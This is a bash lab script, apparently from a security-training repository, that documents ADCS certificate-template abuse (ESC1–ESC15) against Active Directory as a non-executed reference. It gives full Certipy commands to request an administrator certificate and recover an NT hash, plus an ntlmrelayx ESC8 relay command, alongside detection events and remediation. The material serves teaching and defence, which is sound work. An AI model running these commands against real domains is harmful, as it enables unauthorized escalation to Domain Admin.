#!/usr/bin/env bash
# Lab 10 - ADCS ESC reference. NOT EXECUTED.
#
# Samba implements Kerberos, LDAP and SMB but not Active Directory Certificate
# Services, so this lab cannot run against the lab DC. It is shipped as a
# reference: the exact tooling, the expected output, the detection and the fix.
# The evidence records that it is a reference lab, not a claimed execution.
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=../_lib.sh
source "$(dirname "$HERE")/_lib.sh"

LAB_ID="10"
LAB_SLUG="adcs-esc-reference"
LAB_TITLE="ADCS ESC1/ESC8 abuse (reference - requires a Windows CA)"
LAB_SECTIONS="9,10"
evidence_init "$HERE/evidence"
LAB_STATUS=reference

{
  banner "10.1 Scope and why this lab is a reference"
  cat <<'EOF'
This lab targets Active Directory Certificate Services (ADCS).

The lab DC in this repository is Samba 4.x. Samba does not implement ADCS:
there is no Certification Authority, no certificate templates, no Web
Enrollment endpoint and no ICertPassage RPC interface. The ESC techniques below
therefore cannot be demonstrated against LAB.LOCAL.

Rather than fabricate output, this lab ships:
  * the vulnerability conditions to look for,
  * the exact Certipy commands a tester would run against a Windows CA,
  * the expected output shape,
  * the detection events a CA/DC would produce,
  * the remediation.

To execute it for real, deploy a Windows Server with the ADCS role and a
vulnerable template in a disposable lab (see README.md).
EOF
} 2>&1 | tee "$EVIDENCE/01-scope.txt"

{
  banner "10.2 ESC taxonomy (conditions that make a CA abusable)"
  cat <<'EOF'
ESC1  Enrollee-supplied subject + client-auth EKU + low-privileged enrollment.
      Request a certificate with SAN=administrator, authenticate with PKINIT.
ESC2  Any Purpose EKU or no EKU. The certificate can be used for client auth
      and, with an enrollment agent, to sign other requests.
ESC3  Enrollment Agent template available to low-privileged users. Request a
      cert "on behalf of" a Domain Admin.
ESC4  A low-privileged principal has write access to a certificate template
      object. Modify it into ESC1, then enroll.
ESC5  Weak ACLs on the CA object, the NTAuthCertificates object, or the PKI
      container - e.g. the ability to publish a rogue CA.
ESC6  EDITF_ATTRIBUTESUBJECTALTNAME2 set on the CA. Any template can then carry
      an attacker-chosen SAN, even without ESC1.
ESC7  ManageCA / ManageCertificates rights on the CA. Approve pending requests,
      enable SAN, or issue arbitrary certificates.
ESC8  NTLM relay to an HTTP enrollment endpoint (Web Enrollment /certsrv/ or
      the Certificate Enrollment Service). Relay a DC's authentication and
      obtain a certificate for the DC machine account.
ESC9  Weak certificate mapping (StrongCertificateBindingEnforcement < 2) plus
      write access to a user's userPrincipalName. Map a controlled cert to a
      privileged account.
ESC10 Weak mapping with write access to a user's altSecurityIdentities or
      sAMAccountName.
ESC11 NTLM relay to the ICertPassage RPC interface (no HTTP endpoint needed).
ESC13 Issuance policy linked to a group, granting that group's privileges to
      any certificate issued under the policy.
ESC15 EKUwu (CVE-2024-49019): schema-v1 template with Application Policies
      allows an attacker to inject an arbitrary EKU at request time.
EOF
} 2>&1 | tee "$EVIDENCE/02-esc-taxonomy.txt"

{
  banner "10.3 ESC1 proof of concept (run against a Windows CA, not this lab)"
  cat <<'EOF'
# 1. Discover vulnerable templates as any domain user
certipy find -u hd.support@lab.local -p 'Support2026!' \
  -dc-ip 10.0.0.10 -vulnerable -stdout

# Expected (abridged):
#   Template Name      : Vuln-User
#   Enabled            : True
#   Client Authentication: True
#   Enrollee Supplies Subject: True
#   [!] Vulnerabilities : ESC1
#   [!] Enrollment Rights : LAB.LOCAL\Domain Users

# 2. Request a certificate as Domain Admin
certipy req -u hd.support@lab.local -p 'Support2026!' \
  -ca LAB-CA -template Vuln-User \
  -upn administrator@lab.local \
  -dc-ip 10.0.0.10

# Expected:
#   [*] Requesting certificate ...
#   [*] Saved certificate and private key to 'administrator.pfx'

# 3. Use the certificate to obtain a TGT (PKINIT)
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.10

# Expected:
#   [*] Using principal: administrator@lab.local
#   [*] Got TGT
#   [*] Saved credential cache to 'administrator.ccache'
#   [*] Trying to retrieve NT hash for 'administrator'
#   Administrator:500:aad3b435b51404eeaad3b435b51404ee:<ntlm>:<...>

# 4. ESC8 variant: relay a coerced DC authentication to the CA
#    (impacket ntlmrelayx + PetitPotam/PrinterBug/DFSCoerce)
ntlmrelayx.py -t http://lab-ca.lab.local/certsrv/certfnsh.asp \
  -smb2support --adcs --template DomainController
EOF
} 2>&1 | tee "$EVIDENCE/03-esc1-poc.txt"

{
  banner "10.4 Detection"
  cat <<'EOF'
CA-side events (Windows):
  4886  Certificate Services received a certificate request
  4887  Certificate Services approved a certificate request and issued it
  4899  A Certificate Services template was updated        (ESC4)
  4900  Certificate Services template security was updated (ESC4)
  4898  Certificate Services loaded a template

Correlate:
  * a 4887 issued to a low-privileged requester for a template with
    client-auth EKU,
  * a 4768 PKINIT TGT request for an account that did not just log on,
  * a template object modification (5136 on CN=Certificate Templates,)
    followed by new enrollments,
  * HTTP POSTs to /certsrv/certfnsh.asp carrying an NTLM Authorization header
    from a machine account of a DC (ESC8),
  * the Certipy default certificate name / subject patterns (easy to change,
    low fidelity).

Sigma rules for 4886/4887/4899 live in detection/sigma/.
EOF
} 2>&1 | tee "$EVIDENCE/04-detection.txt"

{
  banner "10.5 Remediation"
  cat <<'EOF'
* Remove Supply in request (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT) from every
  template that has a client-auth EKU, unless the template is scoped to a
  privileged enrollment group.
* Remove Any Purpose / no-EKU templates, or restrict enrollment.
* Require CA manager approval for sensitive templates.
* Remove EDITF_ATTRIBUTESUBJECTALTNAME2 from the CA:
    certutil -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
    net stop certsvc && net start certsvc
* Disable Web Enrollment and CES if not needed; if needed, require EPA and
  disable NTLM, and never expose them to untrusted networks.
* Audit template ACLs (ESC4) and CA role assignments (ESC7) quarterly.
* Set StrongCertificateBindingEnforcement=2 and enable KB5014754
  strong mapping to close ESC9/ESC10.
* Treat the CA as Tier 0: it can mint a Domain Admin credential on demand.
EOF
} 2>&1 | tee "$EVIDENCE/05-remediation.txt"

finish_lab "ADCS ESC reference: scope, taxonomy, Certipy PoC, detection events and remediation. Not executed (Samba has no CA)."
